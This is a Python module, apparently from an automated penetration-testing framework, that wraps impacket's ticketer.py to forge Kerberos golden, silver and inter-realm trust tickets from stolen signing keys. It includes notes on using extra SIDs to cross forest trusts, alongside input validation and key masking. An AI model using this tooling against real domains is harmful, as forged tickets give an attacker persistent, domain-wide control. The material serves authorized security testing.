"""Typed wrapper around impacket's `ticketer.py` -- Kerberos ticket forging.

Forged-ticket persistence (The Hacker Recipes `ad/movement/kerberos/forged-tickets/*`) against an
authorized lab: with a stolen signing key, mint a ticket offline (no KDC round-trip) and drop it into
a .ccache.

  golden  forge a TGT from the krbtgt key (full domain control: any user, any group). -spn omitted.
  silver  forge a service ticket from a service-account key (scoped to one service). -spn required.
  trust   forge an inter-realm ticket from a trust key: a service ticket for krbtgt/<other domain>,
          signed with the NT hash of the account named for that domain in this one (SEVENKINGDOMS$
          in a child, dumped with dcsync just_user). It is what the other domain's controller
          accepts as a ticket-granting ticket of its own; with extra_sid it carries a group of
          that domain (The Hacker Recipes, kerberos/trusts: the trust ticket and the SID-history
          ticket; a forest trust filters every RID up to 1000, so the group there is one above).

The signing key (krbtgt NT hash / service-account NT hash or AES key) is KEY MATERIAL supplied as a
SECRET INPUT: it is revealed from the depot at run time, embedded only in the argv the runner execs
(no shell), and starred in every masked/logged command. The forged ccache is KEY MATERIAL OUTPUT:
this module only locates its path (from ticketer's own "Saving/Updating ticket in <f>.ccache" line)
for the runner to move into the depot as a `ticket` -- it never reads or embeds the ticket, and never
logs the signing key. Like the other tool modules this is DATA: the Request model is the allowlist,
every flag a field, build_argv the single place an argument vector is formed. action_class is
intrusive for both kinds (forging a ticket is an offensive write of usable credentials).

INTERFACE VERIFIED against Impacket v0.13.1 (`ticketer.py --help` + the example source in the runner
image, /opt/impacket/bin/ticketer.py):
  * -spn present -> silver; omitted -> golden ("if omitted, golden ticket will be created").
  * -domain and -domain-sid are required; -nthash / -aesKey carry the signing key; the positional
    `target` is the username for the forged ticket.
  * source line 989  ccache.saveFile(self.__target.replace('/','.') + '.ccache')  -> the ccache file
    is the target with '/' rewritten to '.' plus '.ccache'.
  * source line 976  logging.info('Saving/Updating ticket in %s' % (target.replace('/','.')+'.ccache'))
    -> captured on stdout as "[*] Saving/Updating ticket in <name>.ccache" (impacket's example logger
    uses StreamHandler(sys.stdout), INFO lines prefixed "[*] ").
"""

from __future__ import annotations

import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; never the secret, never $-names
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_DOMAIN_SID = re.compile(r"^S-1-5-21-[0-9]+-[0-9]+-[0-9]+$")  # a domain SID (machine/domain identifier)
# the principal the ticket is forged for: a username, optionally a machine `$`, a UPN, or a svc/host
# form (ticketer rewrites '/' to '.' in the ccache name). No spaces/control.
# The first character cannot be '-': this is the tool's POSITIONAL argument, so a principal that
# starts with a dash is read by argparse as a flag ("-h", "-debug"), not as the name to forge for.
_PRINCIPAL = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9._@-]{0,255}\$?(/[A-Za-z0-9._@:-]{1,255})?$")
_SPN = re.compile(r"^[A-Za-z0-9_.-]{1,64}/[A-Za-z0-9_.:@-]{1,255}(/[A-Za-z0-9_.:@-]{1,255})?$")
# an extra SID for the PAC: a domain SID with its last number (a group or an account), or without
_EXTRA_SID = re.compile(r"^S-1-5-21-[0-9]+-[0-9]+-[0-9]+(-[0-9]+)?$")
_RID = re.compile(r"^[0-9]{1,10}$")                    # a group, by its relative id
_TRUST_SPN = re.compile(r"^krbtgt\.[a-z0-9-]+(\.[a-z0-9-]+)+$")   # krbtgt/other.domain, lower case
MAX_GROUPS = 32
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_STARS = "********"


class Kind(str, Enum):
    golden = "golden"   # forge a TGT from the krbtgt key (no -spn)
    silver = "silver"   # forge a service ticket from a service key (-spn required)
    trust = "trust"     # forge an inter-realm ticket from a trust key (-spn krbtgt/<domain>)


class TicketerRequest(BaseModel):
    """A runnable forge: the kind, the domain + domain SID, the principal to forge for, and exactly
    one signing key (the SECRET). The forged ccache it produces never rides this model -- the parser
    returns the path only."""

    model_config = ConfigDict(extra="forbid")

    kind: Kind
    domain: str
    domain_sid: str
    username: str                  # the positional `target`: the principal the ticket is forged for
    spn: str | None = None         # silver: the target service (service/host); trust: krbtgt/<domain>
    extra_sid: str | None = None   # -extra-sid: a SID of another domain carried in the PAC
    groups: list[str] = []         # -groups: groups by relative id, in the PAC (512, 513, ...)
    user_id: int | None = None     # -user-id: the relative id the ticket says the user has
    # exactly one signing key (KEY MATERIAL)
    nthash: str | None = None      # -nthash: krbtgt NT (golden) / service-account NT (silver)
    aes_key: str | None = None     # -aesKey: the AES-128/256 signing key
    dc_ip: str | None = None       # policy target only: the realm's DC (never in argv; ticketer is offline)

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str | None) -> str | None:
        if value is None:
            return None
        import ipaddress as _ip
        value = value.strip()
        try:
            _ip.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("dc_ip: an IP address or hostname (policy target for the realm)")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("domain_sid")
    @classmethod
    def _domain_sid(cls, value: str) -> str:
        value = value.strip()
        if not _DOMAIN_SID.match(value):
            raise ValueError("domain_sid must be a domain SID, e.g. S-1-5-21-1-2-3")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not value or not _PRINCIPAL.match(value):
            raise ValueError("username must be a single principal (no spaces/control characters)")
        return value

    @field_validator("spn")
    @classmethod
    def _spn(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SPN.match(value):
            raise ValueError("spn must be service/host[:port][/realm], e.g. cifs/dc01.corp.example")
        return value

    @field_validator("extra_sid")
    @classmethod
    def _extra_sid(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().upper()
        if not _EXTRA_SID.match(value):
            raise ValueError("extra_sid must be a domain SID with or without its last number, e.g. S-1-5-21-1-2-3-519")
        return value

    @field_validator("groups")
    @classmethod
    def _groups(cls, value: list[str]) -> list[str]:
        if len(value) > MAX_GROUPS or any(not _RID.match(v.strip()) for v in value):
            raise ValueError("groups: relative ids such as 512 or 513 (at most 32)")
        return [v.strip() for v in value]

    @field_validator("user_id")
    @classmethod
    def _user_id(cls, value: int | None) -> int | None:
        if value is None:
            return None
        if not 0 <= value <= 2**32 - 1:
            raise ValueError("user_id: a relative id")
        return value

    @field_validator("nthash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("nthash must be 32 hex characters")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> TicketerRequest:
        keys = sum([self.nthash is not None, self.aes_key is not None])
        if keys != 1:
            raise ValueError("give exactly one signing key: nthash or aes_key")
        if self.kind is Kind.silver and not self.spn:
            raise ValueError("a silver ticket needs spn (the target service)")
        if self.kind is Kind.golden and self.spn:
            raise ValueError("a golden ticket takes no spn (omit it; -spn implies silver)")
        self._check_extras()
        return self

    def _check_extras(self) -> None:
        """The trust kind's SPN, and that a silver ticket carries none of the PAC additions."""
        if self.kind is Kind.trust:
            if not (self.spn or "").lower().startswith("krbtgt/"):
                raise ValueError("a trust ticket needs spn krbtgt/<the other domain's full name>")
            if not _TRUST_SPN.match((self.spn or "").lower().replace("krbtgt/", "krbtgt.")):
                raise ValueError("spn: krbtgt/ followed by the other domain's name, e.g. krbtgt/parent.example")
        elif self.kind is Kind.silver and (self.spn or "").lower().startswith("krbtgt/"):
            raise ValueError("krbtgt/<domain> is a trust ticket: kind trust, signed with the trust key")
        if self.kind is Kind.silver and (self.extra_sid or self.groups or self.user_id is not None):
            raise ValueError("extra_sid, groups and user_id go with a golden or a trust ticket, not a silver one")

    def action_class(self) -> ActionClass:
        return ActionClass.intrusive

    def _key(self) -> str:
        return self.nthash if self.nthash is not None else (self.aes_key or "")


class TicketerSpec(BaseModel):
    """The persistable part: everything but the signing key. The plan stores this and names a depot
    item (credential_id); the engine reveals the key at run time and calls to_request(). The forged
    ccache becomes its own depot `ticket` item via the runner, not this spec."""

    model_config = ConfigDict(extra="forbid")

    kind: Kind
    domain: str
    domain_sid: str
    username: str
    spn: str | None = None
    extra_sid: str | None = None
    groups: list[str] = []
    user_id: int | None = None
    credential_id: str
    dc_ip: str | None = None

    _domain = field_validator("domain")(TicketerRequest._domain.__func__)
    _domain_sid = field_validator("domain_sid")(TicketerRequest._domain_sid.__func__)
    _username = field_validator("username")(TicketerRequest._username.__func__)
    _spn = field_validator("spn")(TicketerRequest._spn.__func__)
    _dc_ip = field_validator("dc_ip")(TicketerRequest._dc_ip.__func__)
    _extra_sid = field_validator("extra_sid")(TicketerRequest._extra_sid.__func__)
    _groups = field_validator("groups")(TicketerRequest._groups.__func__)
    _user_id = field_validator("user_id")(TicketerRequest._user_id.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> TicketerSpec:
        if self.kind is Kind.silver and not self.spn:
            raise ValueError("a silver ticket needs spn (the target service)")
        if self.kind is Kind.golden and self.spn:
            raise ValueError("a golden ticket takes no spn (omit it; -spn implies silver)")
        self._check_extras()
        return self

    _check_extras = TicketerRequest._check_extras

    def action_class(self) -> ActionClass:
        return ActionClass.intrusive

    def to_request(self, **secret) -> TicketerRequest:
        mapped = {}
        for k, v in secret.items():
            if k == "nt_hash":
                mapped["nthash"] = v
            else:
                mapped[k] = v
        return TicketerRequest(
            kind=self.kind, domain=self.domain, domain_sid=self.domain_sid, username=self.username,
            spn=self.spn, extra_sid=self.extra_sid, groups=list(self.groups), user_id=self.user_id,
            dc_ip=self.dc_ip, **mapped,
        )


def _guard(argv: list[str], *, exempt: set[str]) -> list[str]:
    """Refuse any structural argument that is not plain. The signing key (and its masked star) and
    the validated principal/SPN are exempt: they pass their own field validators and the runner execs
    with no shell."""
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_argv(req: TicketerRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for ticketer.py (the script name itself is prepended by the runner).
    golden: -nthash/-aesKey KEY, -domain-sid SID, -domain DOM, <username>. silver adds -spn SPN.
    trust is silver with krbtgt/<domain>; -extra-sid, -groups and -user-id go in front of the
    domain for a golden or a trust ticket. mask=True stars the signing key."""
    key = _STARS if mask else req._key()
    exempt: set[str] = {key, _STARS, req.username}
    if req.spn:
        exempt.add(req.spn)

    argv: list[str] = []
    if req.nthash is not None:
        argv += ["-nthash", key]
    else:
        argv += ["-aesKey", key]
    if req.extra_sid:
        argv += ["-extra-sid", req.extra_sid]
    if req.groups:
        argv += ["-groups", ",".join(req.groups)]
    if req.user_id is not None:
        argv += ["-user-id", str(req.user_id)]
    if req.spn:
        argv += ["-spn", req.spn]
    argv += ["-domain-sid", req.domain_sid, "-domain", req.domain, req.username]
    return _guard(argv, exempt=exempt)


def render_command(req: TicketerRequest) -> str:
    """The masked command line (ticketer.py + argv) for the operator to run by hand."""
    return " ".join(["ticketer.py", *build_argv(req, mask=True)])


def ccache_path(req: TicketerRequest) -> str:
    """The .ccache file ticketer writes: the username with '/' rewritten to '.' plus '.ccache'
    (source line 989). The runner moves this into the depot as a `ticket`."""
    return req.username.replace("/", ".") + ".ccache"


# -- parser --------------------------------------------------------------------------------------
_INFO = r"(?:\[\*\]\s*)?"  # tolerate the impacket "[*] " INFO bullet (and its absence)
# ticketer source line 976: logging.info('Saving/Updating ticket in %s' % (target.replace('/','.')+'.ccache'))
_SAVED = re.compile(_INFO + r"Saving/Updating ticket in (?P<path>\S+\.ccache)")
_ERR = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$")


def parse_ticketer(stdout: str) -> dict:
    """What ticketer produced. ccache is the forged ticket path (KEY MATERIAL) -- returned as a PATH
    only, for the runner to move into the depot, never read/embedded here. saved is the
    "Saving/Updating ticket" line (ticketer only writes the ccache once the forge completes). On
    failure, the first "[-]" error line is surfaced as `error`."""
    out: dict = {"saved": False, "ccache": None, "error": None}
    m = _SAVED.search(stdout)
    if m:
        out["saved"] = True
        out["ccache"] = m.group("path")
        return out
    bullet = next((e.group("msg") for e in (_ERR.match(l.strip()) for l in stdout.splitlines()) if e), None)
    out["error"] = bullet
    return out
